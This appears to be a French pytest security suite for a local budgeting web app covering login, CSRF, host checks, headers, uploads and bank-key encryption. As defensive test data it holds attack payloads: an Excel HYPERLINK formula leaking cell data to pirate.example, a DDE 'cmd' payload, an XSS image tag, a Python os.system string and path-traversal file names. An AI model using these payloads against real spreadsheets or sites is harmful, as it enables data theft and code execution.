"""Sécurité : connexion, CSRF, en-têtes, hôtes, injection de formules Excel, clé bancaire, retour de la banque."""
import html
import io
import json
import threading
from datetime import date

import openpyxl
import pytest
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa

import tresora.app as appli
from tresora import banques
from tresora.classeur import Classeur, _arith
from tresora import classeur


def texte(rep):
    return html.unescape(rep.get_data(as_text=True))


# ---------- connexion ----------
@pytest.mark.sans_connexion_auto
def test_toutes_les_pages_demandent_la_connexion(plan):
    cl = appli.app.test_client()
    for regle in appli.app.url_map.iter_rules():
        if regle.endpoint in ("connexion", "static"):
            continue
        url = regle.rule.replace("<int:ligne>", "2").replace("<uid>", "x")
        for methode in sorted(regle.methods - {"HEAD", "OPTIONS"}):
            cl.get("/connexion")
            with cl.session_transaction() as s:
                jeton = s["csrf"]
            rep = cl.open(url, method=methode, data={"csrf": jeton})
            assert rep.status_code == 302 and rep.headers["Location"].endswith("/connexion"), (methode, url)


@pytest.mark.sans_connexion_auto
def test_premier_mot_de_passe(client):
    assert "au moins 8" in texte(client.post("/connexion", data={"csrf": client.jeton, "mot_de_passe": "court", "confirmation": "court"}))
    assert "mot_de_passe" not in appli.lire_config()
    assert client.post("/connexion", data={"csrf": client.jeton, "mot_de_passe": "bonmotdepasse",
                                           "confirmation": "bonmotdepasse"}).status_code == 302
    assert appli.lire_config()["mot_de_passe"].startswith(("scrypt:", "pbkdf2:"))  # empreinte lente, pas le mot de passe


@pytest.mark.sans_connexion_auto
def test_connexion_change_la_session(client):
    from werkzeug.security import generate_password_hash
    appli.ecrire_config(mot_de_passe=generate_password_hash("bonmotdepasse"))
    avant = client.jeton
    assert client.post("/connexion", data={"csrf": avant, "mot_de_passe": "bonmotdepasse"}).status_code == 302
    with client.session_transaction() as s:
        assert s["connecte"] is True and s.get("csrf") != avant  # session neuve : un vieux cookie volé ne sert plus


@pytest.mark.sans_connexion_auto
def test_mauvais_mot_de_passe_ralenti_et_un_a_la_fois(client, monkeypatch):
    from werkzeug.security import generate_password_hash
    appli.ecrire_config(mot_de_passe=generate_password_hash("bonmotdepasse"))
    pris = []
    monkeypatch.setattr("time.sleep", lambda s: pris.append(appli.VERROU_CONNEXION.locked()))
    rep = client.post("/connexion", data={"csrf": client.jeton, "mot_de_passe": "mauvais"})
    assert "incorrect" in texte(rep) and pris == [True]  # le délai se fait verrou pris : les essais en parallèle attendent
    with client.session_transaction() as s:
        assert not s.get("connecte")


def test_deconnexion_oublie_la_cle(client):
    appli.CLE["pem"] = "cle en clair"
    client.post("/deconnexion", data={"csrf": client.jeton})
    assert appli.CLE["pem"] == ""


# ---------- CSRF ----------
@pytest.mark.parametrize("jeton", [None, "", "faux", "0" * 32])
def test_formulaire_sans_bon_jeton_refuse(plan, client, jeton):
    data = {"date": "2026-03-01", "libelle": "Pirate", "montant": "1", "compte": "Compte courant", "sens": "depense"}
    if jeton is not None:
        data["csrf"] = jeton
    assert client.post("/operations", data=data).status_code == 400
    assert "Pirate" not in [o["libelle"] for o in classeur.operations(Classeur(plan))]


def test_toutes_les_routes_post_refusent_sans_jeton(plan, client):
    for regle in appli.app.url_map.iter_rules():
        if "POST" in regle.methods:
            url = regle.rule.replace("<int:ligne>", "2").replace("<uid>", "x")
            assert client.post(url).status_code == 400, url


# ---------- hôtes, en-têtes, cookies ----------
@pytest.mark.sans_connexion_auto
def test_hote_inconnu_refuse(plan):
    cl = appli.app.test_client()
    for url in ("/connexion", "/", "/banques", "/page-absente"):
        assert cl.get(url, headers={"Host": "pirate.example"}).status_code == 400, url  # DNS rebinding
    assert cl.post("/connexion", headers={"Host": "pirate.example:8765"}, data={"mot_de_passe": "x" * 9}).status_code == 400
    assert "mot_de_passe" not in appli.lire_config() and not appli.VERROU_ECRITURE.locked()
    assert cl.get("/connexion", headers={"Host": "127.0.0.1:8765"}).status_code == 200
    assert cl.get("/connexion", headers={"Host": "localhost:8765"}).status_code == 200


def test_entetes_de_securite(plan, client):
    for url in ("/", "/operations", "/fichier", "/banques", "/connexion"):
        h = client.get(url).headers
        assert h["X-Frame-Options"] == "DENY" and "frame-ancestors 'none'" in h["Content-Security-Policy"], url
        assert h["X-Content-Type-Options"] == "nosniff" and h["Referrer-Policy"] == "no-referrer"
        assert h["Cache-Control"] == "no-store", url
    t = client.get("/fichier/telecharger")
    assert t.status_code == 200 and t.headers["Cache-Control"] == "no-store"
    assert "no-store" not in client.get("/static/app.css").headers.get("Cache-Control", "")


def test_cookie_de_session():
    cl = appli.app.test_client()
    cookie = cl.get("/connexion").headers["Set-Cookie"]
    assert "HttpOnly" in cookie and "SameSite=Lax" in cookie


def test_pas_de_mode_debug():
    assert not appli.app.debug and len(appli.app.secret_key) >= 32


def test_envoi_trop_gros(plan, client):
    gros = io.BytesIO(b"0" * (appli.app.config["MAX_CONTENT_LENGTH"] + 1))
    assert client.post("/fichier", data={"csrf": client.jeton, "envoi": (gros, "x.xlsx")}).status_code == 413


# ---------- écritures en même temps ----------
def test_verrou_relache_meme_apres_une_erreur(plan, client):
    client.post("/operations", data={"csrf": client.jeton, "date": "pas une date"})
    client.post("/banques/valider", data={"csrf": client.jeton})
    assert not appli.VERROU_ECRITURE.locked()


def test_deux_ajouts_en_parallele_tous_gardes(plan):
    def ajoute(i):
        cl = appli.app.test_client()
        cl.get("/connexion")
        with cl.session_transaction() as s:
            jeton = s["csrf"]
        cl.post("/operations", data={"csrf": jeton, "date": "2026-03-01", "libelle": f"Achat {i}", "montant": "1",
                                     "compte": "Compte courant", "sens": "depense"})
    fils = [threading.Thread(target=ajoute, args=(i,)) for i in range(6)]
    for f in fils:
        f.start()
    for f in fils:
        f.join()
    libelles = [o["libelle"] for o in classeur.operations(Classeur(plan))]
    assert sorted(x for x in libelles if x.startswith("Achat")) == [f"Achat {i}" for i in range(6)]


# ---------- injection de formules dans Excel ----------
DANGEREUX = ['=HYPERLINK("http://pirate.example/?"&A1,"Clique")', "=cmd|' /C calc'!A0", "=1+1"]


@pytest.mark.parametrize("libelle", DANGEREUX)
def test_libelle_jamais_ecrit_en_formule(plan, tmp_path, libelle):
    c = Classeur(plan)
    r = classeur.ajouter(c, {"date": date(2026, 3, 1), "compte": "Compte courant", "libelle": libelle, "categorie": libelle,
                   "montant": -1.0, "remarque": libelle, "maman": False})
    classeur.enregistrer(c, tmp_path / "sauv")
    ws = openpyxl.load_workbook(plan)["Opérations"]
    for col in (3, 4, 8):  # Libellé, Catégorie, Remarque (D, E, I)
        cellule = ws.cell(r, col + 1)
        assert cellule.data_type == "s" and cellule.value == libelle
    assert ws.cell(r, 2).data_type == "f"  # la vraie formule du tableau (Mois), elle, reste une formule
    # la ligne suivante ne recopie pas un libellé dangereux comme formule
    c = Classeur(plan)
    r2 = classeur.ajouter(c, {"date": date(2026, 3, 2), "compte": "Compte courant", "libelle": "Normal", "categorie": "",
                    "montant": -1.0, "remarque": "", "maman": False})
    classeur.enregistrer(c, tmp_path / "sauv")
    ws = openpyxl.load_workbook(plan)["Opérations"]
    assert all(ws.cell(r2, k).data_type != "f" for k in range(3, 12))


def test_libelle_de_banque_dangereux_valide(plan, client):
    etat = banques.charger(appli.BANQUES)
    banques.trier([banques._candidat("x1", date(2026, 3, 1), DANGEREUX[0], -5.0, "Compte courant", "banque")],
                  etat, classeur.operations(Classeur(plan)), 2026)
    banques.enregistrer(appli.BANQUES, etat)
    client.post("/banques/valider", data={"csrf": client.jeton, "action": "ajouter", "choix": "x1", "categorie_x1": ""})
    ws = openpyxl.load_workbook(plan)["Opérations"]
    cellules = [c for c in ws["D"] if c.value == DANGEREUX[0]]
    assert cellules and all(c.data_type == "s" for c in cellules)


def test_texte_de_la_banque_echappe_dans_la_page(plan, client):
    etat = banques.charger(appli.BANQUES)
    etat["a_valider"].append(banques._candidat("x2", date(2026, 3, 1), "<img src=x onerror=alert(1)>", -5.0,
                                               "Compte courant", "banque") | {"categorie": ""})
    banques.enregistrer(appli.BANQUES, etat)
    page = client.get("/banques").get_data(as_text=True)
    assert "<img src=x" not in page and "&lt;img src=x" in page
    rep = client.get("/banques/retour?error=x&error_description=<b>gras</b>", follow_redirects=True)
    assert "<b>gras</b>" not in rep.get_data(as_text=True)


@pytest.mark.parametrize("expr", ["__import__('os').system('calc')", "2**999999", "open('x')", "a+1", "[1]*9", "1 if 1 else 2"])
def test_formule_du_plan_jamais_executee(expr):
    with pytest.raises((ValueError, SyntaxError)):
        _arith(expr)


# ---------- fichiers envoyés ----------
def test_nom_de_fichier_envoye_sans_chemin(plan, client):
    contenu = plan.read_bytes()
    rep = client.post("/fichier", data={"csrf": client.jeton, "envoi": (io.BytesIO(contenu), "../../../Windows/pirate.xlsx")})
    assert rep.status_code == 302
    envoyes = list(appli.FICHIERS.iterdir())
    assert [f.name for f in envoyes] == ["Windows_pirate.xlsx"] and envoyes[0].parent == appli.FICHIERS


def test_envoi_pas_xlsx_refuse(plan, client):
    rep = client.post("/fichier", data={"csrf": client.jeton, "envoi": (io.BytesIO(b"MZ"), "virus.exe")}, follow_redirects=True)
    assert "Choisis un fichier .xlsx" in texte(rep) and not appli.FICHIERS.exists()
    rep = client.post("/fichier", data={"csrf": client.jeton, "envoi": (io.BytesIO(b"pas un zip"), "faux.xlsx")}, follow_redirects=True)
    assert "pas un classeur Excel lisible" in texte(rep)
    assert appli.lire_config()["fichier"] == str(plan)  # le fichier courant n'a pas changé


def test_chemin_pas_xlsx_refuse(plan, client):
    rep = client.post("/fichier", data={"csrf": client.jeton, "chemin": "C:\\Windows\\win.ini"}, follow_redirects=True)
    assert "fichier .xlsx" in texte(rep) and appli.lire_config()["fichier"] == str(plan)


# ---------- clé bancaire ----------
def pem_rsa():
    cle = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    return cle.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption())


def test_cle_jamais_en_clair_sur_le_disque(plan, client):
    pem = pem_rsa()
    rep = client.post("/banques/reglages", data={"csrf": client.jeton, "app_id": "app", "mot_de_passe": "motdepasse",
                                                 "cle": (io.BytesIO(pem), "cle.pem")}, follow_redirects=True)
    assert "enregistrés" in texte(rep)
    sur_disque = (appli.BANQUES / "cle.pem").read_bytes()
    assert b"ENCRYPTED PRIVATE KEY" in sur_disque and pem not in sur_disque
    assert appli.CLE["pem"]  # ouverte en mémoire
    for f in appli.BANQUES.iterdir():  # ni l'état ni un autre fichier ne contient la clé en clair
        assert pem.splitlines()[1] not in f.read_bytes()


def test_cle_mauvais_mot_de_passe(plan, client):
    (appli.BANQUES).mkdir()
    (appli.BANQUES / "cle.pem").write_bytes(banques.chiffrer_cle(pem_rsa(), "motdepasse"))
    rep = client.post("/banques/deverrouiller", data={"csrf": client.jeton, "mot_de_passe": "mauvais"}, follow_redirects=True)
    assert "incorrect" in texte(rep) and appli.CLE["pem"] == ""
    with pytest.raises(banques.ErreurBanque):
        banques.ouvrir_cle(appli.BANQUES, "")


def test_cle_non_rsa_refusee():
    from cryptography.hazmat.primitives.asymmetric import ec
    cle = ec.generate_private_key(ec.SECP256R1())
    pem = cle.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption())
    with pytest.raises(banques.ErreurBanque, match="RSA"):
        banques.chiffrer_cle(pem, "motdepasse")


def test_sans_cle_pas_d_appel():
    with pytest.raises(banques.ErreurBanque, match="déverrouille"):
        banques.appel("GET", "/aspsps", "app", "")


# ---------- retour de la banque ----------
def test_retour_banque_sans_bon_etat_refuse(plan, client, monkeypatch):
    appels = []
    monkeypatch.setattr(banques, "ouvrir_session", lambda *a: appels.append(a) or {})
    with client.session_transaction() as s:
        s["banque_etat"] = "attendu"
    for args in ("state=autre&code=c", "code=c", "state=attendu", ""):
        assert "inattendue" in texte(client.get(f"/banques/retour?{args}", follow_redirects=True)), args
    assert appels == []
    rep = client.post("/banques/coller", data={"csrf": client.jeton,
                                               "adresse": "https://127.0.0.1:8765/banques/retour?state=attendu&code=c"},
                      follow_redirects=True)
    assert appels and "0 compte relié" in texte(rep)
    with client.session_transaction() as s:
        assert "banque_etat" not in s  # un état ne sert qu'une fois
    assert "inattendue" in texte(client.get("/banques/retour?state=attendu&code=c", follow_redirects=True))


def test_relier_une_banque_hors_liste(plan, client, monkeypatch):
    monkeypatch.setattr(banques, "demarrer", lambda *a: pytest.fail("ne doit pas appeler la banque"))
    rep = client.post("/banques/relier", data={"csrf": client.jeton, "banque": "Banque pirate"}, follow_redirects=True)
    assert "Choisis une banque dans la liste" in texte(rep)


def test_redirection_vers_la_banque_https_seulement(monkeypatch):
    for url in ("http://pirate.example", "javascript:alert(1)", "", None):
        monkeypatch.setattr(banques, "appel", lambda *a, url=url, **k: {"url": url})
        with pytest.raises(banques.ErreurBanque):
            banques.demarrer("app", "cle", "Banque", "FR", "etat", "https://127.0.0.1/r", 3600)
    monkeypatch.setattr(banques, "appel", lambda *a, **k: {"url": "https://banque.example/auth"})
    assert banques.demarrer("app", "cle", "Banque", "FR", "etat", "https://127.0.0.1/r", 3600) == "https://banque.example/auth"


def test_correspondance_seulement_vers_un_compte_du_plan(plan, client):
    etat = banques.charger(appli.BANQUES)
    etat["comptes"]["u1"] = {"nom": "CC", "fin": "1234", "banque": "B", "jusqua": "", "plan": "", "solde": None, "depuis": ""}
    banques.enregistrer(appli.BANQUES, etat)
    client.post("/banques/comptes", data={"csrf": client.jeton, "plan_u1": "Compte pirate"})
    assert banques.charger(appli.BANQUES)["comptes"]["u1"]["plan"] == ""
    client.post("/banques/comptes", data={"csrf": client.jeton, "plan_u1": "Livret A"})
    assert banques.charger(appli.BANQUES)["comptes"]["u1"]["plan"] == "Livret A"


def test_valider_refuse_autre_annee_ou_compte(plan, client):
    etat = banques.charger(appli.BANQUES)
    etat["a_valider"] += [banques._candidat("y", date(2025, 3, 1), "Vieux", -1.0, "Compte courant", "banque") | {"categorie": ""},
                          banques._candidat("z", date(2026, 3, 1), "Ailleurs", -1.0, "Compte pirate", "banque") | {"categorie": ""}]
    banques.enregistrer(appli.BANQUES, etat)
    for cle in ("y", "z"):
        rep = client.post("/banques/valider", data={"csrf": client.jeton, "action": "ajouter", "choix": cle}, follow_redirects=True)
        assert "ne va pas dans ce plan" in texte(rep)
    assert len(banques.charger(appli.BANQUES)["a_valider"]) == 2  # rien de perdu
    assert len(classeur.operations(Classeur(plan))) == 4


def test_etat_banque_abime_ne_casse_rien(plan, client):
    appli.BANQUES.mkdir()
    (appli.BANQUES / "etat.json").write_text("{pas du json", encoding="utf-8")
    assert client.get("/banques").status_code == 200
    assert banques.charger(appli.BANQUES)["a_valider"] == []


def test_enregistrer_etat_sans_fichier_temporaire_oublie(tmp_path):
    d = tmp_path / "etat"
    banques.enregistrer(d, {"app_id": "a"})
    banques.enregistrer(d, {"app_id": "b"})
    assert [f.name for f in d.iterdir()] == ["etat.json"]
    assert json.loads((d / "etat.json").read_text(encoding="utf-8"))["app_id"] == "b"


def test_releve_trop_gros():
    with pytest.raises(banques.ErreurBanque, match="trop gros"):
        banques.lire_releve("r.csv", b"0" * (5 * 1024 * 1024 + 1), "Compte courant")
